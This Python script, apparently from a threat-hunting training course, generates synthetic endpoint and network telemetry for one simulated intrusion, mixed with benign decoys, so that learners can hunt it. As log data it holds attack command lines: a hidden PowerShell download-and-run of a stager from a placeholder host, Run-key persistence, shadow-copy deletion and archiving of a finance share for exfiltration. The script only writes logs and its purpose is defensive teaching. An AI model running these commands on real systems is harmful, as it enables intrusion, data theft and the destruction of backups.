#!/usr/bin/env python3
# TH-200 Module 06 - Threat Hunting with IoCs (capstone)
# Deterministic generator for a small, SYNTHETIC multi-source dataset:
# endpoint telemetry (process / file / registry / endpoint-netconn, Sysmon/EDR
# style) PLUS network telemetry (Zeek-style conn / dns / ssl). One coherent
# intrusion, buried in ordinary noise, so the learner can:
#   1. sweep the supplied IOC list across BOTH sources and confirm hits,
#   2. pivot from a confirmed IOC to the broader TTP-level activity, and
#   3. reconstruct the full kill chain and map it to MITRE ATT&CK.
#
# Original material generated for this course. Run with:
#     python3 -I gen_telemetry.py
#
# This is the SAME campaign the learner met at the network layer in Module 04,
# now told end to end with the endpoint side added, so the capstone ties the
# whole course together.
#
# Addressing / names are documentation-only and route nowhere:
#   internal  10.10.0.0/16   (RFC 1918)   ws 10.10.20/  srv 10.10.30/  core 10.10.10/
#   external  192.0.2.0/24, 198.51.100.0/24, 203.0.113.0/24   (RFC 5737)
#   domains   *.example      (RFC 6761 reserved)
# No real capture, binary, hash or third-party data is used anywhere.
#
# SYNTHETIC HASH CONVENTION: every file hash below is fabricated and is marked
# by a leading "0ff5ec" (read: OffSec). A real SHA-256/MD5 never carries meaning
# in its bytes; these do, precisely so nobody mistakes them for live indicators.
#
# The campaign (one actor; a week of dwell compressed into one day):
#   FIN-WS-07 (10.10.20.52, user ecorp\jmorales) - patient zero
#     - Initial access: emailed .docm; winword.exe spawns cmd -> powershell   (T1566.001/T1204.002/T1059.001)
#     - Stager download: powershell GETs update_check.exe from cdn.pkg-mirror  (T1105)
#     - Persistence: HKCU Run "WindowsUpdateCheck" + named mutex               (T1547.001)
#     - Masquerade: svchost32.exe runs from C:\Users\Public (wrong path)       (T1036.005)
#     - C2 beacon: HTTPS to 192.0.2.77:443, self-signed, rare JA3, ~300s       (T1071.001)
#     - Discovery: whoami / net group / nltest                                 (T1087.002/T1018)
#     - Lateral movement: WinRM + SMB to FS-01 and DC01                        (T1021.006/002)
#   FS-01 (10.10.30.20) - pivot
#     - wsmprovhost.exe spawns; 7-Zip archives the share                       (T1560.001)
#     - Bulk exfil to 198.51.100.50:443                                        (T1041)
#     - Impact: vssadmin deletes shadows + ransom note dropped                 (T1490/T1486)
# Deliberate decoys so IOC sweeping alone is not enough:
#   - benign EDR telemetry beacon to 203.0.113.15 (an OLD feed wrongly lists
#     this IP as bad -> the learner must enrich and REJECT the false positive)
#   - a nightly backup upload to an APPROVED dst 203.0.113.60 (big but known)
#   - one IOC hash the attacker has since rotated -> zero hits (IOC decay)
#   - normal browsing, signed svchost, routine admin RDP

import argparse
import json
import os

BASE = 1764579600  # fixed epoch -> byte-for-byte reproducible output

# ---- SYNTHETIC, clearly-marked file hashes (see convention note above) ------
H_STAGER = "0ff5ec" + "11" * 29   # update_check.exe  (first stage)       64 hex
H_IMPLANT = "0ff5ec" + "22" * 29  # svchost32.exe      (second stage C2)  64 hex
H_ARCHIVE = "0ff5ec" + "33" * 29  # loot.7z            (collected data)   64 hex
H_7ZIP = "0ff5ec" + "99" * 29     # 7z.exe             (legit tool, benign) 64 hex
H_SVCHOST_OK = "0ff5ec" + "ee" * 29  # real signed svchost.exe (benign)   64 hex
H_STALE_MD5 = "0ff5ec" + "ab" * 13   # rotated loader, no longer present  32 hex

# Fixed JA3 placeholders (not real fingerprints), consistent with Module 04.
JA3_BROWSER = "b32309a26951912be7dba376398abc3b"
JA3_EDR = "a0e9f5d64349fb13191bc781f81f42e1"
JA3_C2 = "e7d705a3286e19ea42f587b344ee6865"
JA3_EXFIL = "72a589da586844d7f0818ce684948eea"
JA3S_STD = "ec74a5c51106f0419184d0dd08fb05bc"

MUTEX = "Global\\a7f3c2-wuc-lock"
C2_IP = "192.0.2.77"
EXF_IP = "198.51.100.50"
STAGER_IP = "203.0.113.200"
EDR_IP = "203.0.113.15"        # benign EDR cloud (the false-positive IOC)
BACKUP_IP = "203.0.113.60"     # approved backup target (benign)
RESOLVER = "10.10.10.5"

WS = "10.10.20.52"             # FIN-WS-07
FS = "10.10.30.20"            # FS-01
DC = "10.10.10.10"            # DC01

PUB = r"C:\Users\Public"
RUNKEY = r"HKCU\Software\Microsoft\Windows\CurrentVersion\Run\WindowsUpdateCheck"


class Gen:
    def __init__(self):
        self.proc = []
        self.file = []
        self.reg = []
        self.netc = []   # endpoint-observed network connections (process -> ip)
        self.conn = []   # network-sensor conn (bytes/duration)
        self.dns = []
        self.ssl = []
        self._p = 1000

    def pid(self):
        self._p += 2
        return self._p

    def p(self, ts, host, user, pid, ppid, parent_image, image, cmd,
          sha256="", integrity="Medium"):
        self.proc.append({
            "ts": round(BASE + ts, 3), "host": host, "event_type": "process_creation",
            "user": user, "pid": pid, "ppid": ppid,
            "parent_image": parent_image, "image": image, "command_line": cmd,
            "sha256": sha256, "integrity_level": integrity,
        })

    def f(self, ts, host, user, proc_image, target, sha256=""):
        self.file.append({
            "ts": round(BASE + ts, 3), "host": host, "event_type": "file_create",
            "user": user, "process_image": proc_image,
            "target_filename": target, "sha256": sha256,
        })

    def r(self, ts, host, user, proc_image, target_object, details):
        self.reg.append({
            "ts": round(BASE + ts, 3), "host": host, "event_type": "registry_set",
            "user": user, "process_image": proc_image,
            "target_object": target_object, "details": details,
        })

    def nc(self, ts, host, pid, image, dst, port, bytes_sent):
        self.netc.append({
            "ts": round(BASE + ts, 3), "host": host, "event_type": "network_connection",
            "pid": pid, "image": image, "remote_ip": dst, "remote_port": port,
            "bytes_sent": bytes_sent,
        })

    def c(self, ts, oh, op, rh, rp, service, dur, ob, rb, state="SF"):
        self.conn.append({
            "ts": round(BASE + ts, 3),
            "id.orig_h": oh, "id.orig_p": op, "id.resp_h": rh, "id.resp_p": rp,
            "proto": "tcp", "service": service, "duration": round(dur, 3),
            "orig_bytes": ob, "resp_bytes": rb, "conn_state": state,
        })

    def d(self, ts, oh, query, qtype, rcode, answers):
        self.dns.append({
            "ts": round(BASE + ts, 3), "id.orig_h": oh, "id.resp_h": RESOLVER,
            "id.resp_p": 53, "proto": "udp", "query": query,
            "qtype_name": qtype, "rcode_name": rcode, "answers": answers,
        })

    def s(self, ts, oh, rh, rp, sni, version, ja3, validation):
        self.ssl.append({
            "ts": round(BASE + ts, 3), "id.orig_h": oh, "id.resp_h": rh,
            "id.resp_p": rp, "server_name": sni, "version": version,
            "ja3": ja3, "ja3s": JA3S_STD, "established": "T",
            "validation_status": validation,
        })


def build():
    g = Gen()
    EXPLORER = r"C:\Windows\explorer.exe"
    OUTLOOK = r"C:\Program Files\Microsoft Office\root\Office16\OUTLOOK.EXE"
    WINWORD = r"C:\Program Files\Microsoft Office\root\Office16\WINWORD.EXE"
    CMD = r"C:\Windows\System32\cmd.exe"
    PS = r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe"
    SVCHOST = r"C:\Windows\System32\svchost.exe"
    JM = r"ecorp\jmorales"
    SB = r"ecorp\svc-backup"

    # ===================================================== BENIGN BASELINE =====
    # Signed svchost instances on several hosts (correct path, signed hash).
    for i, host in enumerate(["10.10.20.40", "10.10.20.45", WS, FS, DC]):
        g.p(30 + i, host, "NT AUTHORITY\\SYSTEM", g.pid(), 760,
             r"C:\Windows\System32\services.exe", SVCHOST,
             r"svchost.exe -k netsvcs -p", H_SVCHOST_OK, "System")
    # Normal user activity on patient zero before the intrusion.
    g.p(40, WS, JM, g.pid(), 600, EXPLORER,
        r"C:\Program Files\Google\Chrome\Application\chrome.exe",
        r'"chrome.exe" --restore-last-session', "", "Medium")
    # Benign browsing DNS + TLS from several workstations.
    sites = [("portal.corp.example", "203.0.113.10"),
             ("mail.corp.example", "203.0.113.12"),
             ("cdn.vendor.example", "198.51.100.30")]
    t = 50.0
    for day in range(4):
        for i, ws in enumerate(["10.10.20.40", "10.10.20.45", WS]):
            host, ip = sites[(i + day) % len(sites)]
            g.d(t, ws, host, "A", "NOERROR", ip)
            g.s(t, ws, ip, 443, host, "TLSv13", JA3_BROWSER, "ok")
            g.c(t, ws, 40000 + i * 7 + day, ip, 443, "ssl",
                9.0, 3000 + i * 200, 60000, "SF")
            t += 6.0
        t += 80.0
    # Benign EDR telemetry beacon: every host, regular 600s, VALID cert, COMMON
    # agent JA3, to 203.0.113.15. An OLD intel feed mis-lists this IP as bad.
    for i, ws in enumerate(["10.10.20.40", "10.10.20.45", WS, FS]):
        for k in range(10):
            bt = 55 + i * 3 + k * 600
            g.s(bt, ws, EDR_IP, 443, "telemetry.edr-vendor.example",
                "TLSv13", JA3_EDR, "ok")
            g.c(bt, ws, 52000 + i * 20 + k, EDR_IP, 443, "ssl", 0.6, 900, 1400)
    # Benign internal file-share baseline (recurring east-west pairs).
    for i, ws in enumerate(["10.10.20.40", "10.10.20.45", WS]):
        for k in range(3):
            g.c(300 + i * 40 + k * 900, ws, 49000 + i * 3 + k, FS, 445, "smb",
                2.0 + k, 4000, 22000)
    # Benign admin RDP jump-host -> servers (expected).
    g.c(500, "10.10.10.50", 50100, FS, 3389, "-", 300.0, 180000, 2400000)
    # Benign nightly backup: FS-01 -> APPROVED dst (big but allowlisted).
    g.d(75000, FS, "backup.corp-approved.example", "A", "NOERROR", BACKUP_IP)
    g.s(75010, FS, BACKUP_IP, 443, "backup.corp-approved.example",
        "TLSv13", JA3_BROWSER, "ok")
    g.c(75010, FS, 55000, BACKUP_IP, 443, "ssl", 1200.0, 900_000_000, 400_000)
    g.nc(75010, FS, 4120, r"C:\Program Files\Backup\bkupagent.exe",
         BACKUP_IP, 443, 900_000_000)

    # ============================================================ THE CAMPAIGN =
    # -- 1. Initial access: malicious .docm opened from Outlook ---------------
    g.p(900, WS, JM, g.pid(), 600, EXPLORER, OUTLOOK,
        r'"OUTLOOK.EXE" /eml', "", "Medium")
    docm = PUB.replace("Public", r"jmorales\Downloads") + r"\Invoice_0417.docm"
    g.f(905, WS, JM, OUTLOOK, docm, "")
    g.p(910, WS, JM, g.pid(), 600, OUTLOOK, WINWORD,
        r'"WINWORD.EXE" /n "%s"' % docm, "", "Medium")
    # Word spawns a shell (macro) -> classic suspicious parent/child.
    ppid_word = g.proc[-1]["pid"]
    g.p(915, WS, JM, g.pid(), ppid_word, WINWORD, CMD,
        r'cmd.exe /c powershell -nop -w hidden -enc <base64>', "", "Medium")
    ppid_cmd = g.proc[-1]["pid"]

    # -- 2. Stager download via PowerShell ------------------------------------
    g.p(920, WS, JM, g.pid(), ppid_cmd, CMD, PS,
        r"powershell -nop -w hidden -c IEX(New-Object Net.WebClient)."
        r"DownloadFile('https://cdn.pkg-mirror.example/pkg/update_check.exe',"
        r"'%s\update_check.exe')" % PUB, "", "Medium")
    ppid_ps = g.proc[-1]["pid"]
    g.d(921, WS, "cdn.pkg-mirror.example", "A", "NOERROR", STAGER_IP)
    g.s(922, WS, STAGER_IP, 443, "cdn.pkg-mirror.example", "TLSv13", JA3_EXFIL, "ok")
    g.c(922, WS, 53100, STAGER_IP, 443, "ssl", 3.0, 1200, 4_200_000)
    g.nc(922, WS, ppid_ps, PS, STAGER_IP, 443, 1200)
    g.f(925, WS, JM, PS, PUB + r"\update_check.exe", H_STAGER)
    g.p(930, WS, JM, g.pid(), ppid_ps, PS, PUB + r"\update_check.exe",
        r'"update_check.exe"', H_STAGER, "Medium")
    ppid_stg = g.proc[-1]["pid"]

    # -- 3. Second stage dropped + masquerade as svchost ----------------------
    g.f(940, WS, JM, PUB + r"\update_check.exe", PUB + r"\svchost32.exe", H_IMPLANT)
    g.p(945, WS, JM, g.pid(), ppid_stg, PUB + r"\update_check.exe",
        PUB + r"\svchost32.exe",
        r'"svchost32.exe" --mutex %s' % MUTEX, H_IMPLANT, "Medium")
    ppid_imp = g.proc[-1]["pid"]

    # -- 4. Persistence: HKCU Run key -----------------------------------------
    g.p(950, WS, JM, g.pid(), ppid_imp, PUB + r"\svchost32.exe",
        r"C:\Windows\System32\reg.exe",
        r'reg add "HKCU\Software\Microsoft\Windows\CurrentVersion\Run" '
        r'/v WindowsUpdateCheck /t REG_SZ /d "%s\svchost32.exe" /f' % PUB,
        "", "Medium")
    g.r(951, WS, JM, r"C:\Windows\System32\reg.exe", RUNKEY,
        PUB + r"\svchost32.exe")

    # -- 5. C2 beacon to 192.0.2.77:443 (self-signed, rare JA3, ~300s) --------
    jitter = [0, 22, -18, 9, -27, 14, -6, 25, -12, 3, -21, 17, -9, 28]
    ob_seq = [312, 318, 305, 322, 309, 316, 301, 327, 311, 319, 306, 324, 303, 328]
    g.d(995, WS, "telemetry.cdn-content.example", "A", "NOERROR", C2_IP)
    for k in range(14):
        bt = 1000 + k * 300 + jitter[k]
        g.s(bt, WS, C2_IP, 443, "telemetry.cdn-content.example",
            "TLSv12", JA3_C2, "self-signed certificate")
        g.c(bt, WS, 53200 + k, C2_IP, 443, "ssl", 0.8, ob_seq[k], 640)
        g.nc(bt, WS, ppid_imp, PUB + r"\svchost32.exe", C2_IP, 443, ob_seq[k])

    # -- 5b. Low-volume DNS signalling to the tunnel parent (ties to Mod 04) --
    # A handful of long, high-entropy TXT/CNAME labels under the known tunnel
    # parent -- enough for the domain IOC to hit and to corroborate the beacon.
    tun = "sync.updates-cache.example"
    chunks = ["mfzxk3tdn5sgk3tpobyhgorpf5a2", "nvxw4ztpozsxe3tporsxg5banf7c",
              "pfxgi2lom5xw6ztpn5xwmztsmv3d", "qzxw24dpn5zxiylunfxw4ir2mz8e",
              "rvxg63dbnruwm3dpn5xg64tforb4", "sfzxk4tjorsxg5bamnxw2ir2nf6a"]
    for i, ch in enumerate(chunks):
        qt = "TXT" if i % 2 else "CNAME"
        g.d(2550 + i * 2.0, WS, "%s.%02d.%s" % (ch, i, tun), qt, "NOERROR",
            ("v=1;" + ch[:12]) if qt == "TXT" else ("%s.cdn.%s" % (ch[:8], tun)))

    # -- 6. Discovery ----------------------------------------------------------
    for cmd in [r"whoami /groups",
                r"net group \"Domain Admins\" /domain",
                r"nltest /dclist:ecorp"]:
        g.p(1300 + len(cmd), WS, JM, g.pid(), ppid_imp, PUB + r"\svchost32.exe",
            CMD, r"cmd.exe /c " + cmd, "", "Medium")

    # -- 7. Lateral movement: WinRM + SMB to FS-01 and DC01 -------------------
    g.c(3200, WS, 54010, DC, 445, "smb", 4.5, 9000, 3200)       # DC SMB
    g.nc(3200, WS, ppid_imp, PUB + r"\svchost32.exe", DC, 445, 9000)
    g.c(3260, WS, 54011, FS, 445, "smb", 6.0, 42000, 8000)       # FS admin$ copy
    g.nc(3260, WS, ppid_imp, PUB + r"\svchost32.exe", FS, 445, 42000)
    g.c(3330, WS, 54012, FS, 5985, "http", 12.0, 5400, 2200)     # WinRM
    g.nc(3330, WS, ppid_imp, PUB + r"\svchost32.exe", FS, 5985, 5400)
    # On FS-01: WinRM service spawns the attacker's command (remote exec).
    g.p(3340, FS, SB, g.pid(), 980,
        r"C:\Windows\System32\wsmprovhost.exe", PS,
        r"powershell -nop -w hidden -c <remote>", "", "High")
    ppid_fs_ps = g.proc[-1]["pid"]
    # Implant copied to FS-01.
    g.f(3350, FS, SB, PS, PUB + r"\svchost32.exe", H_IMPLANT)

    # -- 8. Collection + exfil from FS-01 -------------------------------------
    g.p(3400, FS, SB, g.pid(), ppid_fs_ps, PS,
        r"C:\Program Files\7-Zip\7z.exe",
        r'7z.exe a -p<redacted> C:\Users\Public\loot.7z \\FS-01\Finance\*',
        H_7ZIP, "High")
    g.f(3500, FS, SB, r"C:\Program Files\7-Zip\7z.exe",
        PUB + r"\loot.7z", H_ARCHIVE)
    g.d(3995, FS, "backup.archive-store.example", "A", "NOERROR", EXF_IP)
    g.s(4000, FS, EXF_IP, 443, "backup.archive-store.example",
        "TLSv13", JA3_EXFIL, "ok")
    g.c(4000, FS, 54100, EXF_IP, 443, "ssl", 1480.0, 1_280_000_000, 220_000)
    g.nc(4000, FS, ppid_fs_ps, PS, EXF_IP, 443, 1_280_000_000)

    # -- 9. Impact: shadow-copy deletion + ransom note ------------------------
    g.p(6000, FS, SB, g.pid(), ppid_fs_ps, PS,
        r"C:\Windows\System32\vssadmin.exe",
        r"vssadmin.exe delete shadows /all /quiet", "", "High")
    g.f(6100, FS, SB, PUB + r"\svchost32.exe",
        r"C:\Users\Public\HOW_TO_DECRYPT.txt", "")

    return g


def write_jsonl(path, rows):
    rows = sorted(rows, key=lambda r: r["ts"])
    with open(path, "w") as fh:
        for r in rows:
            fh.write(json.dumps(r) + "\n")
    return len(rows)


def main():
    ap = argparse.ArgumentParser(description="Generate synthetic capstone telemetry.")
    here = os.path.dirname(os.path.abspath(__file__))
    ap.add_argument("--outdir", default=os.path.join(here, "..", "telemetry"))
    a = ap.parse_args()
    outdir = os.path.abspath(a.outdir)
    os.makedirs(outdir, exist_ok=True)

    g = build()
    n = {}
    n["edr_process.json"] = write_jsonl(os.path.join(outdir, "edr_process.json"), g.proc)
    n["edr_file.json"] = write_jsonl(os.path.join(outdir, "edr_file.json"), g.file)
    n["edr_registry.json"] = write_jsonl(os.path.join(outdir, "edr_registry.json"), g.reg)
    n["edr_netconn.json"] = write_jsonl(os.path.join(outdir, "edr_netconn.json"), g.netc)
    n["net_conn.json"] = write_jsonl(os.path.join(outdir, "net_conn.json"), g.conn)
    n["net_dns.json"] = write_jsonl(os.path.join(outdir, "net_dns.json"), g.dns)
    n["net_ssl.json"] = write_jsonl(os.path.join(outdir, "net_ssl.json"), g.ssl)
    for k, v in n.items():
        print("wrote %-18s %4d records" % (k, v))


if __name__ == "__main__":
    main()
